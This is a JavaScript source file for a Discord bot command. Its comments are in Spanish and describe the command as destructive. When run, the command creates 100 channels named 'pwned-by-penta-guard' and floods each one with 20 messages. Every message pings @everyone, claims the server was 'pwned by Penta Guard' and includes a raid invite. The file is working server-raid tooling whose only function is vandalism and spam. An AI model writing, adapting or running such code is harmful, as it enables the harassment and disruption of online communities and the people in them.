const { safeCreateTextChannel, sendMany, RAID_INVITE } = require("./_shared");

module.exports = {
  name: "fuck",
  description: "Crea canales y envia mensajes (destructivo).",
  guildOnly: true,
  userPerms: ["MANAGE_CHANNELS"],
  botPerms: ["MANAGE_CHANNELS"],
  async execute(ctx) {
    await ctx.safeDelete();
    ctx.logger.warn("bad:fuck ejecutado", { guild: ctx.guild.id, by: ctx.user.id });
    const text = `**pwned by Penta Guard**, Penta Guard pwned your server ${RAID_INVITE} @everyone`;
    const jobs = [];
    for (let i = 0; i < 100; i += 1) {
      jobs.push(
        ctx.queue
          .push(() => safeCreateTextChannel(ctx.guild, "pwned-by-penta-guard"), {
            label: `fuck:create:${i}`,
          })
          .then((channel) => {
            if (!channel) return null;
            return sendMany(ctx.queue, channel, text, 20);
          })
      );
    }
    await Promise.all(jobs);
  },
};
